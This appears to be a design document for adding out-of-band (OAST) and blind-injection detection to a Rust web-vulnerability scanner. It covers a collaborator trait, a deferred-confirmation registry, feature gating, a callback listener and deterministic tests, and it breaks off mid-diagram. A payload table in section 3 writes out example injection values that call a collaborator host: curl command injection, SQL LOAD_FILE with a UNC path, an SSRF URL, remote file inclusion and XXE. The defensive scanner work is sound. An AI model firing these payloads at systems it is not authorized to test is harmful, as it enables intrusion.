# v8.0 — OAST & blind/out-of-band injection: ARCHITECTURE / integration design

**Scope of this doc:** the *architecture/integration* dimension of v8.0 research — how the OOB
collaborator seam, the deferred-confirmation model, the token→payload→harness flow, the feature
graph, the built-in listener, output/coverage, and determinism all bolt onto the SHIPPED v7 injection
substrate **without touching the default single-static-musl binary**. Every claim below is grounded in
the real code named in the assignment (signatures quoted inline) or an external URL.

All line/signature references are from a read on 2026-07-18 of `main` (v7.0 SHIPPED, phases 40–45).

---

## 0. The load-bearing facts the design must respect (grounded)

| Fact | Evidence |
|---|---|
| `run_scan` is a **synchronous single pass**: `for detector … for candidate … detector.run(candidate,&harness).await` → append findings; coverage collected AFTER the loop. There is **no drain/poll phase today**. | `src/detect/mod.rs:311-329`, `:343-365` |
| `Detector::run` returns findings **immediately**: `fn run<'a>(&'a self, candidate:&'a Candidate, harness:&'a Harness) -> Pin<Box<dyn Future<Output=anyhow::Result<Vec<Finding>>> + Send + 'a>>` (boxed-future, no `async-trait`). | `src/detect/mod.rs:91-95` |
| `Detector` already carries an `inject`-gated honest-coverage hook: `#[cfg(feature="inject")] fn family_coverage(&self)->Vec<FamilyCoverage>{Vec::new()}`. | `src/detect/mod.rs:110-113` |
| The **one** send chokepoint enforces `scope→method→destructive→budget→rate` in `inject_as_gated`; every door (`inject`,`inject_as`,`inject_json_read`,`ws_send`,`replay_as_metered`,`submit_form_*`) funnels through the same chain + the sole `identity.auth_ctx.send()`. | `src/detect/harness.rs:360-432`, `:443-523`, `:544-623` |
| `Locus` is `#[cfg]`-extensible: `QueryParam / PathSegment / FormField / #[cfg(proto)] JsonBody / #[cfg(inject)] Header`. Payload substitution at any locus is `build_request`'s job — **no per-locus send method**. | `src/detect/candidate.rs:16-40`, harness `build_request` header arm noted at `candidate.rs:33-37` |
| Per-family budget = one `EnumBudget` reserved partition per family (`FamilyBudgets::for_family("sqli").try_spend_one()`), `DEFAULT_PER_FAMILY_PROBES = 64`, list `INJECT_FAMILIES`. | `src/detect/inject/budget.rs:14-60`; used in `sqli.rs:99,126-131` |
| Honest status vocabulary = `CapabilityStatus` 7-lattice `Supported/DiscoveryOnly/Degraded/PolicyBlocked/Unavailable/NotObserved/Unassessed` + `as_str()`/`from_wire()`; **no `NotPresent`**. | `src/capability.rs:26-75` |
| `FamilyCoverage{family,status,note}` (owned Strings, manual snake_case serde, NDJSON tag `family_coverage`). | `src/detect/inject/coverage.rs:20-28,45-76` |
| SARIF rules **auto-derive from `finding.kind`+`f.cwe`** via `rule_for(f)` (deduped first-seen); `to_sarif` already renders `runs[0].properties["evocrawl/family_coverage"]` from `report.family_coverage` when non-empty. **New kinds ⇒ new rules for free; new family rows ⇒ appended for free.** | `src/detect/sarif.rs:63-77,166-178,217-226` |
| `ScanReport` carries `#[cfg(feature="inject")] #[serde(default,skip_serializing_if="Vec::is_empty")] family_coverage`; `write_ndjson` emits it with `kind:"family_coverage"`. | `src/detect/mod.rs:194-196,277-287` |
| Seeded determinism precedent: detectors hold `Mutex<ChaCha8Rng>` seeded from a fixed `u64` + a `static PROBE_COUNTER: AtomicUsize` for grep-unique canaries. | `src/detect/sqli.rs:44,47,97,111-118,121-123` |
| Identity is origin-scoped: own client (redirects off), `OriginScopedJar`, `AuthContext` on an `AuthScope`; `anonymous()` sends no creds; cross-origin ⇒ no creds (`decorate_for_upgrade`). | MAP.md:34-36; `harness.rs:540-541,587-590` |
| Feature discipline: `inject=[]` and `proto=[]` are **dep-free umbrellas**; deps land only in leaf features (`persist=["dep:redb"]`, `proto-ws=["dep:reqwest-websocket"]`). Default `= ["jstier2"]`. | `Cargo.toml:96-136` |
| Send-monopoly is enforced by a source-scan test + `.smtc/analyzers/send-monopoly.yaml` with `sources=[detect,evo]`; `test-bypass` compiles a firing negative control. | MAP.md:58-60,126-128 |

**Design consequence:** v7 confirms **synchronously** (send → inspect response → emit). OOB families
fundamentally cannot — the confirming signal (a DNS/HTTP callback to *our* collaborator) arrives
**after** and **out of band** from the probe response. v8's core architectural addition is therefore a
**pending-probe registry + a post-loop drain/correlate phase**, layered so the non-`oast` build and the
default binary are byte-unchanged.

---

## 1. The `Collaborator` seam — a new `src/oast/` module (Q1)

### 1.1 Where it lives

A **new top-level module `src/oast/`**, gated `#[cfg(feature="oast")]` (precedent: `src/persist.rs`
gated `persist`, `src/protocol/**` gated `proto`, `src/revision.rs`/`src/state.rs` new top-level
modules). It is **not** under `src/detect/` — deliberately, because the collaborator's *own* register/
poll egress is not a probe send and must sit outside the `detect::` send-monopoly scope (see §4).

```
src/oast/
  mod.rs         # Collaborator trait, Token, Interaction, InteractionKind, PendingRegistry, PendingProbe
  test_double.rs # MockCollaborator — in-memory, deterministic, net-free (compiled under `oast`, used by tests)
  drain.rs       # drain_and_correlate(): the post-loop poll→correlate→emit phase
  interactsh.rs  # #[cfg(feature="oast-interactsh")] real external client (RSA/AES crypto isolated here)
  listener.rs    # #[cfg(feature="oast-listener")] built-in DNS/HTTP listener → LocalCollaborator
```

### 1.2 Trait sketch (object-safe, boxed-future — mirrors `Detector`)

The trait must be `Box<dyn Collaborator>`-able and async without `async-trait` (matches the codebase's
`Detector`/`Executor` boxed-future convention, `mod.rs:79-95`). `mint` is **sync + deterministic**
(no network — that is what makes seeded tests net-free); `register`/`poll`/`deregister` are async.

```rust
// src/oast/mod.rs  (#[cfg(feature = "oast")])
use std::pin::Pin; use std::future::Future;
use crate::capability::CapabilityStatus;

/// What kind of out-of-band interaction a payload aims to provoke (selects the domain/URL shape).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum InteractionKind { Dns, Http }   // DNS + HTTP cover SQLi/cmdi/SSRF/XXE/RFI OOB in v8

/// A minted, unique callback target to embed in ONE payload. `id` is the correlation token that
/// re-appears in the interaction's subdomain; `domain`/`url` are ready to splice into a payload.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Token { pub id: String, pub domain: String, pub url: String }

/// One received out-of-band interaction, already correlated to a token id by the backend/subdomain.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Interaction {
    pub token_id: String,           // parsed from the interaction subdomain == Token.id
    pub kind: InteractionKind,      // Dns | Http (protocol actually observed)
    pub source_ip: String,          // the TARGET's egress IP (evidence the target, not us, called out)
    pub raw: String,                // normalized detail (query name / request line + headers), bounded
    pub timestamp: String,
}

pub trait Collaborator: Send + Sync {
    /// One-time session setup with the backend (network for interactsh; no-op for the test double).
    fn register<'a>(&'a self) -> Pin<Box<dyn Future<Output = anyhow::Result<()>> + Send + 'a>>;

    /// Mint a fresh unique callback target. SYNC + DETERMINISTIC under a seeded counter — NO network.
    fn mint(&self, kind: InteractionKind) -> Token;

    /// Fetch interactions seen since the last poll (network for interactsh; scripted for the double).
    fn poll<'a>(&'a self) -> Pin<Box<dyn Future<Output = anyhow::Result<Vec<Interaction>>> + Send + 'a>>;

    /// Tear down the session (network for interactsh; no-op default).
    fn deregister<'a>(&'a self) -> Pin<Box<dyn Future<Output = anyhow::Result<()>> + Send + 'a>> {
        Box::pin(async { Ok(()) })
    }

    /// Honest availability for the coverage table: Supported when registered+reachable, else
    /// Unavailable (not configured) / Degraded (registered, poll failing).
    fn status(&self) -> CapabilityStatus;
}
```

`correlate(token)` from the assignment is realized as **string equality** `interaction.token_id ==
pending.token_id` inside the drain (§2.3): interactsh/Collaborator servers already extract the
correlation id from the subdomain (external ref [I-corr]), so the client never does fuzzy matching —
it's an exact-key lookup, which is also what keeps the drain deterministic.

### 1.3 Two impls behind the one trait

- **`interactsh::InteractshClient`** (`#[cfg(feature="oast-interactsh")]`, real, network): RSA-4096
  keypair local, `register` POSTs `{public-key, secret-key, correlation-id}`, `poll` GETs by
  `{correlation-id, secret}`, decrypts each interaction (RSA-OAEP-SHA256 unwraps the AES key, AES-256
  decrypts the payload), `deregister` POSTs `{correlation-id, secret}`. Wire shape + crypto grounded in
  external refs [I-arch][I-crypto]. **The crypto lives ONLY in this file** so the risk surface (§9) is
  isolated and the `oast` umbrella stays dep-free.
- **`test_double::MockCollaborator`** (compiled under `oast`, used by every net-free test): holds a
  fixed base domain (`"test.oast.local"`), a seeded `ChaCha8Rng` for `mint`, and a `Mutex<VecDeque<
  Interaction>>` "inbox" the test pre-loads. `register`/`deregister` are no-ops; `poll` drains the
  scripted inbox. This is the injectable seam that makes async OOB confirmation deterministic and
  net-free (§8), mirroring `EchoDetector`/`EchoExecutor` test doubles (`test_detector.rs`,
  `evo/execute.rs`).

Both are handed to detectors + drain as `Arc<dyn Collaborator>` — the same `Arc`-of-trait-object
pattern `Harness`/`Identity` already use (`mod.rs:304-307`).

---

## 2. Deferred / async confirmation model (Q2) — the fundamental shift

### 2.1 Two coexisting confirmation paths

v8 families split into two families of oracle, and **both must coexist in the one `Detector` loop**:

| Path | Families | Confirms | Emits in `run()`? | Needs Collaborator? |
|---|---|---|---|---|
| **A. Synchronous / time-based** | time-blind SQLi, time-blind cmdi | in-loop wall-clock timing, statistically calibrated | **Yes** (like v7 `sqli`) | **No** |
| **B. Deferred / OOB-callback** | OOB-blind SQLi, OOB-blind cmdi, SSRF, OOB XXE, RFI | later collaborator callback | **No** (records a pending probe, returns `Ok(vec![])`) | **Yes** |

Path A reuses the v7 discipline almost verbatim: send a benign baseline, send a `SLEEP(N)`-class
payload, measure the delta through the harness, repeat K times, require the timing separation to hold
against baseline RTT jitter — the direct analogue of `sqli.rs`'s stability-baselined boolean
differential (`sqli.rs:286-338`), but on the time axis. It emits a `Finding` synchronously. **Risk-first
ordering puts Path A first** (STATE.md:71) because it is collaborator-independent and independently
shippable.

Path B is the architectural novelty below.

### 2.2 The pending-probe registry (Path B)

```rust
// src/oast/mod.rs  (#[cfg(feature = "oast")])
use crate::detect::findings::{ReproducibleRequest, Severity, Confidence};

/// Everything needed to synthesize a Finding when a token later correlates. Recorded at send time,
/// consumed at drain time. Owned Strings (RT:B1 convention) so it can ride report structs.
#[derive(Debug, Clone)]
pub struct PendingProbe {
    pub token_id: String,
    pub family: String,                 // detector name(): "ssrf" | "sqli-blind-oob" | …
    pub kind: String,                   // Finding.kind to emit on a hit
    pub cwe: u32,
    pub endpoint: String,               // candidate.endpoint_template
    pub param: String,                  // inject::param_name(candidate)
    pub payload: String,                // the payload actually sent (token embedded)
    pub request: ReproducibleRequest,   // from HarnessResult.request — redaction already applied
    pub severity: Severity,
    pub confidence: Confidence,         // Firm once a callback fires
}

/// Concurrency-safe registry shared by every OOB detector + the drain. DashMap keyed by token_id
/// (the crate already depends on `dashmap`, Cargo.toml:23) ⇒ O(1) correlate, no new dep.
#[derive(Default)]
pub struct PendingRegistry { inner: dashmap::DashMap<String, PendingProbe> }
impl PendingRegistry {
    pub fn record(&self, p: PendingProbe) { self.inner.insert(p.token_id.clone(), p); }
    pub fn take(&self, token_id: &str) -> Option<PendingProbe> {
        self.inner.remove(token_id).map(|(_, v)| v)
    }
    pub fn drain_unfired(&self) -> Vec<PendingProbe> { /* for NotObserved coverage accounting */ }
}
```

The registry is `Arc<PendingRegistry>`, constructed in the Scan arm and handed to (a) each OOB detector
and (b) the drain — exactly how `Arc<Identity>`/`Arc<ScanConfig>` are threaded today (`main.rs:665-710`).

### 2.3 An OOB detector's `run()` (records, never confirms)

An OOB `Detector` reuses the v7 skeleton (`sqli.rs:215-342`) but its `run()` ends by **recording**, not
emitting:

```rust
// sketch — src/detect/oob/ssrf.rs (feature = "oast")
fn run<'a>(&'a self, candidate:&'a Candidate, harness:&'a Harness)
    -> Pin<Box<dyn Future<Output=anyhow::Result<Vec<Finding>>> + Send + 'a>> {
  Box::pin(async move {
    if !self.spend() { return Ok(vec![]); }                 // per-family EnumBudget (§budget)
    let tok = self.collaborator.mint(InteractionKind::Http); // deterministic, sync, no net
    let payload = tok.url.clone();                            // SSRF: full callback URL as the param value
    let res = gate_or_return!(harness.inject(candidate, &payload).await); // THROUGH the chokepoint
    self.registry.record(PendingProbe {
        token_id: tok.id, family: "ssrf".into(), kind: "ssrf".into(), cwe: 918,
        endpoint: candidate.endpoint_template.clone(), param: inject::param_name(candidate),
        payload, request: res.request, severity: Severity::High, confidence: Confidence::Firm,
    });
    { self.obs.lock().probed = true; }
    Ok(Vec::new())                                            // NO synchronous finding
  })
}
```

`gate_or_return!` is the existing neutral-deny macro (`sqli.rs:200-213`): a scope/method/destructive/
budget denial stops the candidate without recording a pending probe (nothing was sent → no callback can
come → no false pending).

### 2.4 The drain / correlate phase — where it fits the scan loop

`run_scan` stays **byte-identical** (its signature is a stable contract; `mod.rs:298-303`). The drain is
a **separate gated step in the Scan arm of `main.rs`**, run *after* `run_scan` returns:

```rust
// main.rs Command::Scan, after `let mut report = detect::run_scan(...).await?;` (main.rs:709-710)
#[cfg(feature = "oast")]
if let Some(collab) = &oast_collaborator {                 // Some(...) only when configured (§6/CLI)
    crate::oast::drain::drain_and_correlate(
        &mut report, collab.as_ref(), &pending_registry, oast_poll_cfg,
    ).await;
}
```

```rust
// src/oast/drain.rs  (#[cfg(feature = "oast")])
pub async fn drain_and_correlate(
    report: &mut ScanReport, collab: &dyn Collaborator,
    reg: &PendingRegistry, cfg: PollConfig,                // {rounds, interval}
) {
    for _ in 0..cfg.rounds {                               // rounds=1, interval=0 in tests ⇒ deterministic
        let hits = collab.poll().await.unwrap_or_default();
        for it in hits {
            if let Some(p) = reg.take(&it.token_id) {      // exact-key correlate
                report.findings.push(Finding {
                    kind: p.kind, severity: p.severity, confidence: p.confidence, cwe: Some(p.cwe),
                    endpoint: p.endpoint, param: p.param, payload: p.payload,
                    evidence: format!("oob: {:?} callback from target egress {} (token {}) — {}",
                                      it.kind, it.source_ip, it.token_id, it.raw),
                    request: p.request,
                });
            }
        }
        if reg.is_empty() { break; }
        if cfg.interval > Duration::ZERO { tokio::time::sleep(cfg.interval).await; }
    }
    // honest coverage: unfired pendings ⇒ their families report NotObserved (probed, no callback);
    // never "clean". Reconciled into report.family_coverage (§7).
}
```

**Why post-loop, not per-candidate:** callbacks are asynchronous and may arrive seconds after the probe
(interactsh default poll ~5 s, Burp ~60 s — external refs [I-arch][B-poll]). Draining once at end (with
a small bounded number of rounds) collects all callbacks in one place, keeps `run_scan` untouched, and
makes the whole thing a single deterministic step under the test double. A **periodic mid-scan poll** is
an optional refinement (a background task calling the same `drain_and_correlate` with `rounds=1`) but is
NOT required for correctness and adds nondeterminism risk — recommend the single end-of-scan drain for
v8, with the interval/rounds tunable via CLI for real runs.

**Alternative considered & rejected:** widening `run_scan`'s signature with an `Option<OobContext>`. It
would touch the byte-stable orchestrator and force every caller/test to thread a `None`. Keeping the
drain in `main.rs` + `src/oast/drain.rs` preserves `run_scan` exactly and mirrors how P38 attached
`adapter_capabilities` *after* `run_scan` (`main.rs:711-716`).

---

## 3. Token → payload → locus flow (Q3)

The token threads through the **existing** loci with **zero new harness send method** — because a token
is just payload bytes and `build_request` already substitutes payloads at every `Locus`:

| Locus (existing) | v8 OOB payload example | Send door (existing) |
|---|---|---|
| `QueryParam` / `PathSegment` / `FormField` | `http://<tok.domain>/x` (SSRF), `1;curl <tok.domain>` (cmdi-oob), `1' UNION SELECT LOAD_FILE(CONCAT('\\\\',<tok.domain>,'\\a'))--` (sqli-oob) | `harness.inject(candidate, payload)` — `harness.rs:326-332` |
| `#[cfg(proto)] JsonBody` | token spliced into a GraphQL/JSON field | `harness.inject_json_read(...)` (read-classified POST) — `harness.rs:475-495` |
| `#[cfg(inject)] Header` | token in a header value (e.g. a URL-bearing header) | `inject` over a `Locus::Header` candidate — `candidate.rs:33-39` |
| WS frame | token in a WS text frame | `harness.ws_send(...)` (needs `allow_destructive`) — `harness.rs:544-623` |
| RFI-specific | `http://<tok.domain>/shell.txt` in an `include`-shaped param | `harness.inject` |
| XXE-specific | XML body whose external entity SYSTEM points at `http://<tok.domain>/x` | `harness.inject_json`-analogue / form body via `inject` |

Candidate synthesis reuses the v7 machinery verbatim: `CandidateExtractor::extract(surface)` for the
default loci and, under `proto`, `inject::synth::synthesize_protocol_candidates(surface)` for JSON/
GraphQL planes (`sqli.rs:220-228`). Parameter labelling reuses `inject::param_name(candidate)`
(`inject/mod.rs:28-38`). **The token is minted per-probe (unique) and embedded as the payload string;
the Locus decides where those bytes land; the harness decides whether they leave.** Nothing about the
token bypasses a gate.

XXE and RFI may need **new candidate shapes** (an XML-body locus for XXE; recognizing `path=`/`file=`/
`include=`-style params for RFI) — these are additive `candidates()` widenings inside the family
detectors (precedent: path-traversal "widens path-segment candidates in its OWN `candidates()`",
`mod.rs:39-45`), not new `Locus` variants unless XML bodies prove to need one (a `#[cfg(feature="oast")]
Locus::XmlBody` is the fallback if a JSON body can't carry the DOCTYPE cleanly).

---

## 4. Harness integration — the probe vs. poll boundary (Q4)

This is the most security-sensitive boundary in v8. State it precisely:

- **Probe-carrying requests** (the request that plants the token in the target) go **exclusively through
  the existing gated doors** — `inject` / `inject_json_read` / `ws_send` / `inject` over `Locus::Header`.
  No new egress, no new gate, no parallel client for probes. The five-gate chain
  (`scope→method→destructive→budget→rate`, `harness.rs:372-405`) applies unchanged. Read-safe: OOB
  payloads are all reads (a `SELECT`, an `include` of a remote URL, an outbound fetch) — a non-idempotent
  method still needs `allow_destructive` (gate 2), and `ws_send` is already destructive-gated
  (`harness.rs:571-575`).
- **Collaborator register/poll/deregister** is the client's **own outbound HTTP**, and it is
  **architecturally separate from probe sends**:
  - It targets the **collaborator server** (`--oast-server`), which is *by definition out of the target
    scope* — so it must NOT be forced through the harness's scope gate (gate 1 would reject it). This is
    the deliberate, single, security-reviewed exception to "all egress via harness."
  - It lives in `src/oast/interactsh.rs` (a **new top-level module, not under `src/detect/`**), so the
    send-monopoly source-scan + `.smtc/analyzers/send-monopoly.yaml` (`sources=[detect,evo]`,
    MAP.md:126-128) do **not** falsely flag it — and v8 MUST add `oast` to that spec's explicit,
    documented allowlist/carve-out with the rationale: *the poll channel is not a probe channel; it
    carries no target payload and reaches only the operator's own collaborator.* A dedicated
    source-scan assertion should prove `src/detect/**` and `src/evo/**` still contain zero direct
    reqwest (unchanged), while the ONE `oast` reqwest client is confined to `src/oast/interactsh.rs`.
  - **Origin discipline (anti-SSRF-vector, the §constraint "must NOT become an SSRF/exfil vector"):** the
    collaborator client is **origin-locked** — it only ever connects to the single configured
    `--oast-server` base URL, using the token/secret from registration. It **never** dereferences a
    target-controlled URL, never follows a redirect off the collaborator origin (reqwest client with
    redirects off, like `Identity`, MAP.md:34), and never echoes target data outbound except the opaque
    correlation id. Therefore a hostile target cannot steer the poll channel; the scanner cannot be
    turned into a relay. The built-in listener (§6) is even stronger — it *listens only*, never fetches.

**Boundary summary (one line):** *the target calls US out-of-band (that's the signal); WE call only our
own collaborator to collect it — and every request that touches the TARGET still goes through the one
harness chokepoint.*

---

## 5. Feature-gating layout (Q5)

Mirror the v6 pattern exactly: a **dep-free umbrella** + leaf features that add deps, all OFF the
default. Grounded in `Cargo.toml:96-136` (`proto`/`inject` are `[]` umbrellas; `proto-ws`/`persist` add
deps via `dep:`).

```toml
# --- v8.0 OAST & blind/OOB injection (all OFF by default; default binary byte-unchanged) ---

# Dep-free umbrella: the Collaborator trait + Token/Interaction, PendingRegistry, drain, the test
# double, AND all v8 family oracles (time-based + OOB). Implies `inject` (reuses Locus/FamilyCoverage/
# EnumBudget/param_name/differential). ZERO new crates ⇒ enabling `oast` alone keeps the graph on
# existing crates (reqwest-via-a-new-oast-client, serde_json, dashmap, rand_chacha, base64-via-reqwest).
oast            = ["inject"]

# The real external interactsh/Burp-compatible client backend. The ONLY place new crates enter, and
# ONLY under this leaf: RSA-OAEP + AES for interactsh wire-compat (see §9 for the crate/risk analysis).
oast-interactsh = ["oast", "dep:rsa", "dep:aes", "dep:cfb-mode"]   # (or dep:aes-gcm if server is GCM)

# Opt-in built-in DNS/HTTP listener → LocalCollaborator (self-hosted, no external server). Off the
# default binary; follows the sidecar/persist opt-in precedent.
oast-listener   = ["oast"]                # hand-rolled minimal DNS/HTTP capture ⇒ no new crate (§6)
```

Key points:
- **`oast` is dep-free** — so time-based families + the trait + the test double + net-free tests compile
  and run with **no new crate at all**, exactly like `inject` shipped dep-free in v7. This lets Path A
  (time-based) and the whole OOB *plumbing* be tested without ever pulling crypto.
- **Crypto is quarantined to `oast-interactsh`** — the one place banned-dep-class scrutiny concentrates.
  Because it is OFF the default graph, the "default single-static-musl binary byte-unchanged" +
  "`cargo tree -e no-dev` sha256 == baseline" invariants hold trivially (the same way `persist` adds
  redb only under `dep:redb`). New crates must still be pure-Rust/musl-clean/no-`*-sys`/no-second-TLS
  (§9 confirms RustCrypto `rsa`/`aes`/`cfb-mode` qualify).
- The banned-dep-class CI gate (`scripts/banned-dep-gate.sh`, MAP.md:241-250) extends with an `oast`
  negative control: assert the crypto crates are ABSENT from the default graph and PRESENT (gate fires)
  under `--features oast-interactsh` — mirroring the redb negative control.
- Default binary: `default = ["jstier2"]` unchanged; none of `oast*` in it ⇒ byte-identical.

---

## 6. Built-in listener architecture (Q6)

Feature `oast-listener`, opt-in, **never on the default binary**. It provides a `LocalCollaborator` that
implements the **same `Collaborator` trait** (§1.2), so detectors/drain are backend-agnostic.

**In-process vs out-of-process:** recommend **in-process** (simpler, one binary, no IPC) rather than the
sidecar's out-of-process model — the isolation reason for the sidecar (a browser/chromiumoxide C
dependency that would break self-containment, MAP.md:112) does not apply here; a listener is pure tokio
net. It stays clean because it's feature-gated off the default. (Out-of-process remains a fallback if
binding privileged ports inside the scanner process is undesirable operationally.)

**Shape:**
- `register()` binds, under the configured local domain, tokio listeners: UDP:53 (DNS) and TCP:80/443
  (HTTP), spawned as tasks writing captured interactions into a `Mutex<VecDeque<Interaction>>` inbox.
- `mint(kind)` returns `Token{ id, domain:"<id>.<local-domain>", url:"http://<id>.<local-domain>/" }`
  from a seeded counter (deterministic, same as the test double).
- `poll()` drains the inbox (no network — it's local capture).
- **DNS capture needs only the QNAME**, so a **~40-line hand-rolled DNS query-name parser** (read the
  question section, extract labels) suffices — **zero new crate** (avoids `hickory-proto`/`trust-dns`).
  HTTP capture reuses tokio net + a tiny HTTP/1.1 request-line parser, exactly like the in-process
  fixture server the test suite already stands up (`Cargo.toml:147-150` dev tokio; `tests/…`). Both are
  bounded reads (cap bytes like `MAX_INJECTION_BODY_BYTES`, `harness.rs:1257`) so a flood can't amplify.

**Origin/scope discipline (not an open relay):** the listener is **capture-only** — it answers DNS with
a canned/NXDOMAIN-or-A record and HTTP with a fixed 200/empty body, and it **never fetches, forwards, or
proxies** anything. It records an interaction ONLY when the subdomain parses to a token WE minted
(unknown subdomains are dropped). It therefore cannot be abused as an SSRF pivot or exfil relay. Binding
:53/:80/:443 needs elevated privileges — documented as an operator responsibility, and the listener
binds to an operator-specified interface (default loopback for tests).

---

## 7. Output & coverage integration (Q7)

**Findings — zero SARIF code change needed.** SARIF rules auto-derive from `finding.kind`+`f.cwe` via
`rule_for` (`sarif.rs:63-77,170-176`), and `result_for` maps each finding (`sarif.rs:178`). So each new
v8 finding kind becomes a new SARIF rule *for free* (precedent: cross-object BOLA needed no SARIF change,
MAP.md:239). JSON/NDJSON already stream findings generically (`mod.rs:246-255`). New kinds + CWEs:

| Family / detector `name()` | `Finding.kind` | CWE | Path |
|---|---|---|---|
| `sqli-blind-time` | `sqli-blind-time` | 89 | A (sync timing) |
| `cmdi-blind-time` | `cmdi-blind-time` | 78 | A (sync timing) |
| `sqli-blind-oob` | `sqli-blind-oob` | 89 | B (OOB) |
| `cmdi-blind-oob` | `cmdi-blind-oob` | 78 | B (OOB) |
| `ssrf` | `ssrf` | 918 | B (OOB) |
| `xxe-oob` | `xxe-oob` | 611 | B (OOB) |
| `rfi` | `rfi` | 98 | B (OOB) |

Distinct detector names (not reusing v7's `sqli`/`cmdi`) keep each family's honest coverage row separate
and `--scan`-selectable (`filter_by_names`, `mod.rs`), and register into the existing registry alongside
the v7 seven (`main.rs:683-702`). Register them under `#[cfg(feature="oast")]` in the same block.

**Coverage — reuses `FamilyCoverage` + `CapabilityStatus` verbatim.** Each v8 detector overrides
`family_coverage()` (`mod.rs:110-113`), `run_scan` already collects it (`mod.rs:352-365`), it already
serializes to JSON (nested), NDJSON (`kind:"family_coverage"`, `mod.rs:277-287`), and SARIF
(`runs[0].properties["evocrawl/family_coverage"]`, `sarif.rs:217-223`). **v8 needs no output-layer code
beyond the new detectors' `family_coverage()` bodies + the drain's coverage reconciliation.**

**Honest-status mapping (the §9.3 contract — the crux for OOB):**

| Situation | Status | Rationale |
|---|---|---|
| OOB family, collaborator **not configured** | `Unavailable` (or `PolicyBlocked` if `oast` compiled but no `--oast-server`/listener) | **NEVER `NotObserved`** — no callback channel means we literally cannot observe; reporting "clean" would be a false negative (LOCKED constraint §9.3, STATE.md:71) |
| OOB feature **not compiled** | `Unavailable` | feature absent, present in table |
| Probed, callback fired + correlated | `Supported` | confirmed Firm |
| Probed, no callback within drain window | `NotObserved` | probed, nothing observed (≠ not present) |
| Time-based, jitter too high to separate | `Degraded` | oracle ran but calibration inconclusive |
| Budget partition exhausted before probing all loci | `Unassessed` | reachability/budget prevented assessment |

The drain reconciles `report.family_coverage`: a family with a fired+correlated pending → `Supported`;
with only unfired pendings → `NotObserved`; with pendings but the collaborator poll itself failed →
`Degraded`. Time-based families set their own status in `run()` like v7.

---

## 8. Determinism & the net-free test story (Q8)

Every stochastic/network axis has a deterministic seam:

1. **Seeded token minting.** `mint` draws from a per-collaborator `Mutex<ChaCha8Rng>` seeded from a fixed
   `u64` (+ a `static AtomicUsize` counter for uniqueness) — the exact pattern `SqliDetector` uses
   (`sqli.rs:97,111-118,44,121-123`). Same seed ⇒ same token stream ⇒ reproducible payloads and
   reproducible `token_id`s across runs.
2. **Net-free async confirmation via the test double.** Tests construct `MockCollaborator`, pre-load its
   inbox with scripted `Interaction`s whose `token_id`s match the ones `mint` will produce under the test
   seed, wire it into the OOB detectors + drain, run `run_scan` then `drain_and_correlate` with
   `PollConfig{rounds:1, interval:0}`. No socket opens; the whole OOB round-trip (mint→send-through-a
   fixture-server-harness→record→poll→correlate→emit) is deterministic. This mirrors the shipped
   net-free discipline (in-process fixture server, seeded RNG, `EchoDetector`/`EchoExecutor` doubles).
3. **Deterministic time-based oracle under test.** Path A must not depend on real wall-clock sleeps in
   `cargo test`. Inject a `Clock`/RTT source (a trait with a real impl + a scripted test impl feeding
   synthetic per-probe durations), so "SLEEP(N) detected" is decided from injected timings, not actual
   delays — keeping tests fast and deterministic while the statistical calibration logic is exercised.
4. **Firing negative control per family (LOCKED).** Each family ships a fixture where it must NOT fire: a
   time-based negative control feeds uniform (no-delay) synthetic timings; an OOB negative control runs a
   `MockCollaborator` whose inbox is empty (no callback ⇒ `NotObserved`, no finding). This proves the
   oracle is falsifiable, not a rubber stamp — the v7 discipline generalized.
5. **interactsh crypto tested with a fixed vector.** `oast-interactsh` decryption is unit-tested against a
   pinned RSA keypair + a known `{encrypted-aes-key, encrypted-data}` producing a known plaintext
   interaction — no server, no network, fully deterministic.

---

## 9. Open decisions & risks (route to red-team / REQUIREMENTS)

1. **`rsa` crate carries RUSTSEC-2023-0071 (Marvin timing attack).** External ref [C-rust] confirms
   RustCrypto `rsa` is pure-Rust/musl-clean/no-OpenSSL (qualifies under the banned-dep-*class* rule) but
   is flagged for a timing side-channel on RSA decryption. **Threat-model note:** in the OAST client, RSA
   private-key decryption happens on OUR side over an HTTPS poll channel; a network attacker would have to
   time our decrypts — a materially weaker exposure than a TLS server, but non-zero and honest to
   surface. This echoes the v6 rejection of `serde_yml` for RUSTSEC-2025-0068 (`Cargo.toml:71-72`).
   **Recommendation:** keep the crypto quarantined to `oast-interactsh` (OFF default), document the CVE +
   threat model, and note the built-in `oast-listener` + a self-hosted interactsh with encryption
   disabled are **crypto-free** alternatives. `ring` (already in-graph) **cannot** substitute — it exposes
   RSA sign/verify but **not** RSA-OAEP decryption, so interactsh wire-compat mandates the `rsa` crate or
   a non-encrypting server. Flag for the roadmap red-team as the single biggest dependency decision.
2. **AES mode drift.** interactsh historically uses **AES-256-CFB** (IV prepended); recent docs mention
   **AES-256-GCM** (external ref [I-crypto]). The client must detect/support the server's mode; CFB needs
   `aes`+`cfb-mode`, GCM needs `aes-gcm`. Verify against the exact target server at implementation time
   (verify-don't-recall). Both are pure-Rust RustCrypto.
3. **Time-based FP-proneness (LOCKED concern, STATE.md:71).** Network jitter/load make timing oracles
   noisy — require K repeats + median/variance calibration against a same-locus baseline RTT, and a
   firing negative control; report `Degraded` when separation is inconclusive rather than guessing.
4. **Send-monopoly spec carve-out.** Adding the ONE `oast` reqwest client (poll channel) requires an
   explicit, documented allowlist entry in the send-monopoly source-scan + `.smtc` spec; the assertion
   must still prove `detect::`/`evo::` are reqwest-free and the client is confined to
   `src/oast/interactsh.rs`. Design the carve-out to be *fireable* (a negative control that trips it).
5. **Privileged port binding** for `oast-listener` (:53/:80/:443) — operator responsibility; default to
   loopback in tests.

---

## 10. Integration map (one glance)

```mermaid
graph TD
  subgraph default["default binary (byte-unchanged, no oast)"]
    RS[run_scan loop] --> DET[v7 detectors]
  end
  subgraph oast["#cfg(oast) — off default"]
    subgraph pathA["Path A: time-based (no collaborator)"]
      TA[sqli-blind-time / cmdi-blind-time run] -->|sync timing via harness| HAR
      TA -->|emit Finding in run| RS
    end
    subgraph pathB["Path B: OOB-callback"]
      OD[ssrf/xxe/rfi/sqli-oob/cmdi-oob run] -->|mint token| COL[Collaborator: mint]
      OD -->|probe payload w/ token| HAR[harness.inject/inject_json_read/ws_send]
      OD -->|record| REG[PendingRegistry]
    end
    HAR -->|five-gate chain| TGT[(target)]
    TGT -.->|OUT-OF-BAND callback| CBK[interactsh server / built-in listener]
